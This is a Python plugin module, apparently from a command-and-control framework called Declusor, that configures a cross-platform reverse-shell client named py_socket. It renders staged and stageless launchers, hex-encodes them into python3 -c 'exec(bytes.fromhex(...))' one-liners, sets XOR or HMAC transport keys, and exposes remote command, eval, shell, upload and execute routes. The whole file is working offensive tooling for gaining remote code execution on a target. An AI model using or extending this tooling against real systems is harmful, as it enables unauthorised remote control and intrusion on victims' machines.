"""Python socket client plugin extension, runtime adapter, and asset processor."""

import os
from collections.abc import Mapping
from pathlib import Path
from typing import Final

from declusor import config, contract, core, lang, util

from .connection import PySocketConnection
from .renderer import PySocketRenderer

_DEFAULT_ROOT = Path(__file__).resolve().parents[2]


class PySocketConfig(contract.ParsedArguments, total=False):
    """Client-specific configuration options for py_socket."""


class PySocketPlugin(contract.IPluginExtension[PySocketConfig]):
    """Plugin that configures the Python reverse-shell client.

    Registers the ``py_socket`` client, which deploys a self-contained Python
    agent compatible with any Python 3.6+ environment. Unlike the shell_socket
    client, this agent operates cross-platform (Linux, macOS, Windows) and
    evaluates payloads natively in the Python runtime via ``exec``, or through
    the operating system shell via ``subprocess``.
    """

    name = "py_socket"
    """Unique plugin identifier."""

    description = "Cross-platform Python reverse-shell with in-memory execution and subprocess fallback."
    """Human-readable plugin description."""

    version = "1.0.0"
    """SemVer version string."""

    author = "Declusor Team"
    """Author identifier."""

    options_type = PySocketConfig
    """Parsed options schema type."""

    routes = {
        config.OfficialRoute.LOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.LOAD.value],
        config.OfficialRoute.COMMAND.value: core.OFFICIAL_ROUTES[config.OfficialRoute.COMMAND.value],
        config.OfficialRoute.EVAL.value: core.OFFICIAL_ROUTES[config.OfficialRoute.EVAL.value],
        config.OfficialRoute.SHELL.value: core.OFFICIAL_ROUTES[config.OfficialRoute.SHELL.value],
        config.OfficialRoute.UPLOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.UPLOAD.value],
        config.OfficialRoute.EXECUTE.value: core.OFFICIAL_ROUTES[config.OfficialRoute.EXECUTE.value],
    }
    """Supported route table mappings."""

    supported_launcher_kinds: frozenset[config.LauncherKind] = frozenset(
        {
            config.LauncherKind.STAGED,
            config.LauncherKind.STAGELESS,
        }
    )
    """Set of supported launcher delivery kinds."""

    @classmethod
    def configure_parser(cls, parser: contract.IArgumentParser, /) -> None:
        """Register py_socket-specific command-line arguments."""

        return None

    @classmethod
    def extract_options(cls, raw: Mapping[str, object], /) -> PySocketConfig:
        """Extract and construct typed options for py_socket."""

        return PySocketConfig()

    @classmethod
    def build_config(
        cls,
        host: str,
        port: int,
        options: PySocketConfig,
        /,
        filesystem: contract.PluginFilesystem | None = None,
        mode: config.ExecutionMode = config.DEFAULT_EXECUTION_MODE,
    ) -> contract.PluginConfig[PySocketConfig]:
        """Build the py_socket client configuration."""

        resolved_filesystem = filesystem or contract.PluginFilesystem.from_root(_DEFAULT_ROOT)

        return contract.PluginConfig(
            kind=cls.name,
            host=host,
            port=port,
            options=options,
            options_type=cls.options_type,
            filesystem=resolved_filesystem,
            mode=mode,
        )

    @classmethod
    def validate(cls, plugin_config: contract.PluginConfig[PySocketConfig], /) -> None:
        """Validate the py_socket client configuration."""

        launcher_file = plugin_config.filesystem.launchers / "py_socket_client.py"

        if not launcher_file.is_file():
            raise config.ParserError(f"Client launcher file does not exist: {launcher_file}")

        if plugin_config.launcher_kind is config.LauncherKind.STAGED:
            stager_file = plugin_config.filesystem.launchers / "py_socket_stager.py"

            if not stager_file.is_file():
                raise config.ParserError(f"Stager launcher file does not exist: {stager_file}")

    @classmethod
    def build_runtime(cls, plugin_config: contract.PluginConfig[PySocketConfig], /) -> contract.IPluginRuntime:
        """Build the py_socket runtime from client configuration."""

        return PySocketRuntime(plugin_config)


class PySocketRuntime(contract.IPluginRuntime):
    """Runtime adapter between Python client configuration and its transport."""

    DEFAULT_WRAPPER_TEMPLATE: Final[str] = "python3 -c 'exec(bytes.fromhex(\"$DECLUSOR_SCRIPT\"))'"
    """Default shell invocation template for monolithic stageless launcher."""

    STAGED_WRAPPER_TEMPLATE: Final[str] = "python3 -c '$DECLUSOR_SCRIPT'"
    """Shell invocation template for lightweight staged loader."""

    def __init__(self, plugin_config: contract.PluginConfig[PySocketConfig], /) -> None:
        """Initialize Python client runtime with active configuration, renderer, and processor."""

        self._plugin_config = plugin_config
        self._renderer = PySocketRenderer()
        self._expected_ack = util.hash_sha256(config.DEFAULT_CLIENT_ACK_SEED)
        self._processor = PySocketProcessor(plugin_config.filesystem)

    @property
    def processor(self) -> contract.IPluginProcessor:
        """The Python client file store."""

        return self._processor

    @property
    def launcher(self) -> contract.LauncherDelivery:
        """Return the rendered Python client launcher delivery envelope."""

        kind = self._plugin_config.launcher_kind
        rendered_bytes = self._processor.render_launcher(
            self._plugin_config.host,
            self._plugin_config.port,
            acknowledge=self._expected_ack,
            kind=kind,
            transport_layer=self._plugin_config.transport_layer,
            transport_key=self._plugin_config.transport_key,
        )

        wrapper = self.STAGED_WRAPPER_TEMPLATE if kind is config.LauncherKind.STAGED else self.DEFAULT_WRAPPER_TEMPLATE

        return contract.LauncherDelivery(
            script=rendered_bytes,
            wrapper_template=wrapper,
            kind=kind,
        )

    def create_connection(self, transport: contract.ITransport, /) -> contract.IConnection:
        """Create a py_socket connection for an accepted transport channel."""

        stage1_payload: bytes | None = None
        if self._plugin_config.launcher_kind is config.LauncherKind.STAGED:
            stageless_bytes = self._processor.render_launcher(
                self._plugin_config.host,
                self._plugin_config.port,
                acknowledge=self._expected_ack,
                kind=config.LauncherKind.STAGELESS,
                transport_layer=self._plugin_config.transport_layer,
                transport_key=self._plugin_config.transport_key,
            )
            stage1_payload = bytes.fromhex(stageless_bytes.decode("ascii"))

        return PySocketConnection(
            transport,
            self._renderer,
            self._processor,
            expected_ack=self._expected_ack,
            timeout=self._plugin_config.timeout or config.DEFAULT_CONNECTION_TIMEOUT,
            stage1_payload=stage1_payload,
        )


def _resolve_transport_key_hex(
    transport_layer: config.TransportLayer,
    transport_key: bytes | None,
) -> str:
    """Return hex-encoded active transport key for the selected transport layer."""

    if transport_layer is config.TransportLayer.XOR:
        return (transport_key if transport_key is not None else config.DEFAULT_XOR_KEY).hex()

    if transport_layer is config.TransportLayer.HMAC:
        return (transport_key if transport_key is not None else config.DEFAULT_HMAC_KEY).hex()

    return (transport_key or b"").hex()


class PySocketProcessor(core.AssetProcessor):
    """Filesystem adapter for Python client templates, libraries and payloads.

    Resolves launchers, libraries and modules from the plugin's own self-contained
    assets directory, with support for user-specified overlay directories.
    """

    def __init__(
        self,
        filesystem: contract.PluginFilesystem,
        library_extensions: tuple[str, ...] = (".py",),
        module_extensions: tuple[str, ...] = (".py",),
    ) -> None:
        """Initialize asset processor with filesystem paths and permitted extensions."""

        super().__init__(
            filesystem,
            library_extensions=library_extensions,
            module_extensions=module_extensions,
            library_separator=b"\n\n",
        )

    def render_launcher(
        self,
        host: str,
        port: int,
        /,
        *,
        acknowledge: bytes = b"",
        kind: config.LauncherKind = config.LauncherKind.STAGELESS,
        transport_layer: config.TransportLayer = config.DEFAULT_TRANSPORT_LAYER,
        transport_key: bytes | None = None,
    ) -> bytes:
        """Read, interpolate, sanitize, and return client launcher script."""

        transport_name = transport_layer.value
        transport_key_hex = _resolve_transport_key_hex(transport_layer, transport_key)

        if kind is config.LauncherKind.STAGED:
            stager_path = self._filesystem.launchers / "py_socket_stager.py"

            try:
                stager_template = stager_path.read_text(encoding="utf-8")
            except OSError as error:
                raise config.ConnectionError(f"Failed to read stager script: {error}") from error

            rendered = util.format_template(
                stager_template,
                HOST=host,
                PORT=str(port),
                DECLUSOR_HOST=host,
                DECLUSOR_PORT=str(port),
                DECLUSOR_TRANSPORT=transport_name,
                DECLUSOR_TRANSPORT_KEY=transport_key_hex,
                DECLUSOR_MAX_TLV_FRAME_SIZE=str(config.MAX_TLV_FRAME_SIZE),
            )

            return rendered.strip().encode("utf-8")

        launcher_path = self._filesystem.launchers / "py_socket_client.py"

        try:
            client_script_template = launcher_path.read_text(encoding="utf-8")
        except OSError as error:
            raise config.ConnectionError(f"Failed to read client script: {error}") from error

        hex_ack = acknowledge.hex()
        rendered = util.format_template(
            client_script_template,
            HOST=host,
            PORT=str(port),
            ACKNOWLEDGE=hex_ack,
            DECLUSOR_HOST=host,
            DECLUSOR_PORT=str(port),
            DECLUSOR_ACK=hex_ack,
            DECLUSOR_CH_EXIT=str(int(config.ChannelType.PROCESS_EXIT)),
            DECLUSOR_CH_STDOUT=str(int(config.ChannelType.STDOUT)),
            DECLUSOR_CH_HEARTBEAT=str(int(config.ChannelType.HEARTBEAT)),
            DECLUSOR_MAX_TLV_FRAME_SIZE=str(config.MAX_TLV_FRAME_SIZE),
            DECLUSOR_TRANSPORT=transport_name,
            DECLUSOR_TRANSPORT_KEY=transport_key_hex,
        )

        sanitized = lang.python.sanitize_source(rendered)
        encoded = sanitized.encode("utf-8").hex()

        return encoded.encode("ascii")

    def find_module(self, module_name: str, /) -> Path | None:
        """Resolve an on-demand module by name or relative path."""

        clean_name = module_name.removeprefix("modules/").removeprefix(f"modules{os.sep}")
        return super().find_module(clean_name)

    def load_library(self, library_path: Path | str, /) -> bytes:
        """Load a single library by path or name."""

        path = Path(library_path)
        resolved = (self._filesystem.libraries / path).resolve() if not path.is_absolute() else path.resolve()
        return super().load_library(resolved)

    def load_module(self, module_path: Path | str, /) -> bytes:
        """Load one operator-selected module from the modules directory."""

        path = Path(module_path)
        resolved = (self._filesystem.modules / path).resolve() if not path.is_absolute() else path.resolve()
        return super().load_module(resolved)
